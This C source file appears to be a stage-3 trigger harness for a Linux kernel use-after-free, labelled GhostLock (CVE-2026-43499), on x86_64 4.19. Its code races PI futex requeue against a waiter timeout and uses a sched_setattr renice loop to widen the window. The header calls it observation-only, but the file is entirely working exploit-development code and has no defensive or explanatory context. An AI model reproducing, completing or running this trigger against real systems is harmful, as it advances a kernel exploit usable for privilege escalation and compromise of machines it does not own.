/* trigger.c — GhostLock (CVE-2026-43499) trigger harness, x86_64/4.19.  STAGE 3.
 *
 * Goal: get FUTEX_CMP_REQUEUE_PI to actually requeue our WAIT_REQUEUE_PI waiter
 * onto the PI target (v0 EAGAIN'd because it dropped the consumer thread + retry),
 * then observe the timeout/requeue race that opens the UAF window. Still
 * observation-only: no reclaim, no corruption. Worst case = clone VM reboot.
 *
 * Usage: gl_trigger [iters] [mode]   mode: 0=plain requeue test, 1=race (default 1)
 */
#include "kutil.h"

#define CORE            0
#define CONSUMER_CORE   1

static int route_wait_ms = 1000;   /* waiter FUTEX timeout */
static int settle_ms     = 100;    /* let waiter enter kernel wait before requeue */
static int race_mode     = 1;

static volatile uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_started, route_done;
static atomic_int waiter_tid, requeued_ok, consume_go, consume_stop;

struct sched_attr {
  uint32_t size, sched_policy;
  uint64_t sched_flags;
  int32_t  sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime, sched_deadline, sched_period;
};
static long sched_setattr_(pid_t pid, struct sched_attr *a, unsigned fl) {
  return syscall(SYS_sched_setattr, pid, a, fl);
}

/* Consumer: while armed, repeatedly renice the waiter tid. Each sched_setattr on
 * a task blocked in the PI chain forces rt_mutex_adjust_prio[_chain] to re-walk,
 * which is the pressure that widens/wins the requeue-vs-timeout race. */
static void *consumer_thread(void *arg) {
  (void)arg;
  pin_to_cpu(CONSUMER_CORE);
  int seen = 0;
  while (!atomic_load(&consume_stop)) {
    int seq = atomic_load(&consume_go);
    if (!seq || seq == seen) { sched_yield(); continue; }
    seen = seq;
    int tid = atomic_load(&waiter_tid);
    for (int i = 0; i < 20000 && atomic_load(&consume_go) == seq; i++) {
      struct sched_attr a = {0};
      a.size = sizeof(a);
      a.sched_policy = 0;                 /* SCHED_OTHER */
      a.sched_nice = (i & 1) ? 19 : -20;  /* flip nice to force prio recompute */
      sched_setattr_(tid, &a, 0);
    }
  }
  return NULL;
}

static void *waiter_thread(void *arg) {
  (void)arg;
  atomic_store(&waiter_tid, gettid_());
  if (sys_futex(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0)
    pr_err("waiter lock chain errno=%d\n", errno);
  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) usleep(300);

  struct timespec to;
  clock_gettime(CLOCK_MONOTONIC, &to);
  to.tv_sec  += route_wait_ms / 1000;
  to.tv_nsec += (route_wait_ms % 1000) * 1000000L;
  if (to.tv_nsec >= 1000000000L) { to.tv_sec++; to.tv_nsec -= 1000000000L; }

  atomic_store(&waiter_waiting, 1);
  errno = 0;
  long r = sys_futex(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &to, &f_pi_target, 0);
  int e = errno;
  /* r==0 => requeued AND acquired the PI lock (requeue path worked).
   * ETIMEDOUT after a successful requeue => we rode the race edge. */
  if (r == 0) atomic_store(&requeued_ok, 1);
  atomic_store(&route_done, 1);
  if (r == 0) sys_futex(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  sys_futex(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  (void)e;
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  if (sys_futex(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0)
    pr_err("owner lock target errno=%d\n", errno);
  while (!atomic_load(&waiter_ready)) usleep(300);
  atomic_store(&owner_started, 1);
  sys_futex(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  sys_futex(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

/* returns requeue syscall ret, sets *eout */
static long do_requeue(int *eout) {
  long rq = -1; int e = 0;
  for (int tries = 0; tries < 2000; tries++) {
    errno = 0;
    rq = sys_futex(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    e = errno;
    if (rq >= 0 || e != EAGAIN) break;
    usleep(50);
  }
  *eout = e;
  return rq;
}

static void run_once(int *rq_ok, int *rq_eagain, long *rq_ret, int *rq_e) {
  f_wait = f_pi_target = f_pi_chain = 0;
  atomic_store(&waiter_ready, 0); atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0); atomic_store(&route_done, 0);
  atomic_store(&requeued_ok, 0);

  pthread_t w, o;
  pthread_create(&w, NULL, waiter_thread, NULL);
  pthread_create(&o, NULL, owner_thread, NULL);
  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) usleep(300);
  usleep(settle_ms * 1000);

  if (race_mode) atomic_fetch_add(&consume_go, 1); /* arm consumer for this run */

  int e; long rq = do_requeue(&e);
  *rq_ret = rq; *rq_e = e;
  if (rq >= 0) (*rq_ok)++; else if (e == EAGAIN) (*rq_eagain)++;

  while (!atomic_load(&route_done)) usleep(500);
  if (race_mode) atomic_store(&consume_go, 0);
  pthread_join(w, NULL);
  pthread_join(o, NULL);
}

int main(int argc, char **argv) {
  setvbuf(stderr, NULL, _IONBF, 0);
  raise_nofile();
  pin_to_cpu(CORE);

  int iters = (argc > 1) ? atoi(argv[1]) : 50;
  if (argc > 2) race_mode = atoi(argv[2]);

  pthread_t cons;
  pthread_create(&cons, NULL, consumer_thread, NULL);

  pr_info("GhostLock x86_64 trigger (%s) iters=%d race=%d wait=%dms\n",
          BUILD_LABEL, iters, race_mode, route_wait_ms);

  int rq_ok = 0, rq_eagain = 0, acquired = 0;
  long last_rq = 0; int last_e = 0;
  for (int i = 0; i < iters; i++) {
    run_once(&rq_ok, &rq_eagain, &last_rq, &last_e);
    if (atomic_load(&requeued_ok)) acquired++;
    if ((i % 10) == 9)
      pr_info("  %d/%d  requeue_ok=%d eagain=%d acquired=%d (last ret=%ld e=%d)\n",
              i + 1, iters, rq_ok, rq_eagain, acquired, last_rq, last_e);
  }
  atomic_store(&consume_stop, 1);
  pthread_join(cons, NULL);

  pr_ok("done: requeue_ok=%d eagain=%d acquired(r==0)=%d / %d\n",
        rq_ok, rq_eagain, acquired, iters);
  return 0;
}
